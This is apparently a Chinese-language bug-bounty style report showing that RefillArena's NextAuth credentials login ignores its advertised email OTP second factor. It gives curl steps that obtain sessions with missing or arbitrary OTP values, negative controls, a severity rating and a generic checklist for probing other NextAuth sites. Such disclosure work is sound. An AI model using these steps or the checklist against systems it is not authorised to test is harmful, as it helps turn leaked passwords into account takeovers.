# RefillArena：NextAuth credentials 登录的邮箱 OTP 第二因子服务端从未强制

## 结论

`POST /api/auth/callback/credentials` 只校验 `email` + `password`。口令正确时：

| otp 取值 | 结果 |
|---|---|
| 字段完全不传 | `200 {"url":"https://<target>/en"}` + `Set-Cookie: __Secure-next-auth.session-token=<JWE>` |
| `otp=000000` | 同上 200 |
| `otp=`（空串） | 同上 200 |
| `otp=999999` | 同上 200 |

而前端明确宣称存在两步验证：登录页 chunk（`/_next/static/chunks/app/%5Blang%5D/login/page-*.js`）里有
`OTP_REQUIRED` / `OTP_INVALID` / `OTP_RATE_LIMITED` 三个分支、`maxLength:6 inputMode:"numeric" pattern:"[0-9]*"`
的验证码输入框、以及「Verification code sent to your email / Enter the verification code sent to your email」
文案；「Resend OTP」的实现是重新调一次 `signIn("credentials",{email,password})`。
但服务端从未下发、从未校验、从未返回过 `OTP_REQUIRED`。

## 前置条件

- 一个**口令已知**的合法账号（本项目用的是自建账号，非他人账号）。
- 同一 CookieJar 内先 `GET /api/auth/csrf` 取 token；NextAuth 的 callback 强制 CSRF 校验。
- https + `--noproxy '*'` 直连：Cookie 名带 `__Secure-` 前缀，http 或代理改写都会导致 Cookie 不落地。

## 复现步骤

### 0) 可选：前端自称有双因子的证据

```bash
curl -sS --noproxy '*' "https://<target>/" | grep -oE '_next/static/chunks/[^"]+\.js' | head
# 在 login/page-*.js 中 grep：
#   OTP_REQUIRED / OTP_INVALID / OTP_RATE_LIMITED / maxLength:6 / inputMode:"numeric" / otpSent / otpInvalid
```

### 1) 取 CSRF token

```bash
JAR=/tmp/jar.txt; rm -f $JAR
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" -c $JAR -b $JAR "https://<target>/api/auth/csrf"
# 200 {"csrfToken":"<64 hex>"}
```

### 2) 四变体登录（核心阳性）

```bash
CSRF=<上一步的 csrfToken>
EMAIL=<account@example.com>        # urlencoded
PASS='<password>'                  # urlencoded

# a) 完全不携带 otp 字段
curl -sS --noproxy '*' -A "$UA" -c $JAR -b $JAR -D - \
  -X POST "https://<target>/api/auth/callback/credentials" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "csrfToken=$CSRF&email=$EMAIL&password=$PASS&callbackUrl=https%3A%2F%2F<target>%2Fen&json=true"
# 期望：HTTP/2 200 / {"url":"https://<target>/en"} / Set-Cookie: __Secure-next-auth.session-token=<JWE>

# b) c) d) 分别追加 &otp=000000、&otp=、&otp=999999 —— 结果逐字节同形（均为 200）
```

判据：**只要 otp 的四种取值产生完全相同的成功响应，且服务端从未返回 `OTP_REQUIRED` / `OTP_INVALID`，第二因子即为未实现**，而不是「我们猜对了码」。

### 3) 会话归属确认（排除伪造/死 Cookie）

```bash
curl -sS --noproxy '*' -A "$UA" -b $JAR "https://<target>/api/auth/session"
# 200 {"user":{"name":"...","email":"<account@example.com>","id":"<24hex>","role":"user","emailVerified":false},
#      "expires":"<ISO8601>"}
# 注意 emailVerified=false 也能拿到完整会话 —— 邮箱验证同样不是登录前置
```

### 4) 会话真实可用（不是只会回 session 的空壳）

```bash
curl -sS --noproxy '*' -A "$UA" -b $JAR "https://<target>/api/user/points"
# 200 {"available":0,"lifetime":0,"redeemed":0}

curl -sS --noproxy '*' -A "$UA" -b $JAR "https://<target>/api/user/store-credit"
# 200 {"success":true,"data":{"availableUsd":0,...}}
```

### 5) 第二个独立账号复核（排除单账号特例）

同一流程换 `email=<account2@example.com>`、不传 otp → 同样 200 + 可用会话。
任何一个自有账号上 `OTP_REQUIRED` 分支都从未被触发 ⇒ 该第二因子是**全站未启用**，不是某账号配置异常。

## 阴性对照与边界（必做，防止夸大）

```bash
# 错口令 + otp=000000
curl -sS --noproxy '*' -A "$UA" -X POST "https://<target>/api/auth/callback/credentials" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "csrfToken=<新token>&email=$EMAIL&password=WrongPass%21zz9&otp=000000&json=true"
# 401 {"url":"https://<target>/api/auth/error?error=CredentialsSignin&provider=credentials"}
# 随后 GET /api/auth/session 返回 {}（无会话）
```

因此**不构成免密登录 / 匿名 ATO**：口令仍是唯一实际因子，缺陷本质是「第二因子不生效」。

其它已排除的旁边路（同一目标实测，记录以免重复投入）：

- 省略 `password`（只给 email + otp）→ `401 ...error=data%20and%20hash%20arguments%20required`，是 Node bcrypt 的原生异常串，说明后端走 `bcrypt.compare(password, hash)`。
- 自研端点 `POST /api/login` 对 `{email}` + otp 的 13 种免密变体（`otp:''/null/'000000'/123456/code/otpCode/token/空 password/null password`）一律 **500 空体**，与「只发 email」逐字节同形 ⇒ 该端点只认 email+password，otp 同样被忽略。
- 独立发码/校验端点不存在：对 171+ 个客户端 chunk `grep -E 'send-otp|sendOtp|request-otp|verify-otp|/api/otp'` 零命中；前端「Resend OTP」就是再调一次 `signIn(credentials,{email,password})`。
- 买家已知邮箱（非自有）+ 错口令 / 空口令 + otp=000000 → 均 401 CredentialsSignin，无差异。

## 定级与影响

- **medium**：需先掌握口令，不是免密接管；但把「口令泄露」直接升级为完整账号接管，并使站点向用户承诺的双因子完全失效（防凭据复用、防钓鱼二次确认的价值归零）。
- 对礼品卡业务的含义：拿到任意一个已注册账号口令即可直接登录消费余额/查看订单，无需接触受害者邮箱；反之若仅掌握口令而无邮箱访问权限，此缺陷让攻击链不再需要邮箱。

## 同类目标通用判据（NextAuth 站点）

1. `GET /api/auth/providers` 只回 `credentials` ⇒ 常见自研登录。
2. 前端 chunk 里搜 `OTP_` / `otp` / `twoFactor` / `mfa`：有 UI 不等于服务端有校验。
3. 用「四变体」法（缺失 / 空 / 000000 / 999999）逐一打 callback，**看响应是否逐字节同形**；再看服务端是否真的下发过验证码（找 `send-otp` 类端点或邮件触发）。
4. 一定要有阴性对照（错口令），否则无法区分「OTP 不校验」和「整个认证缺失」。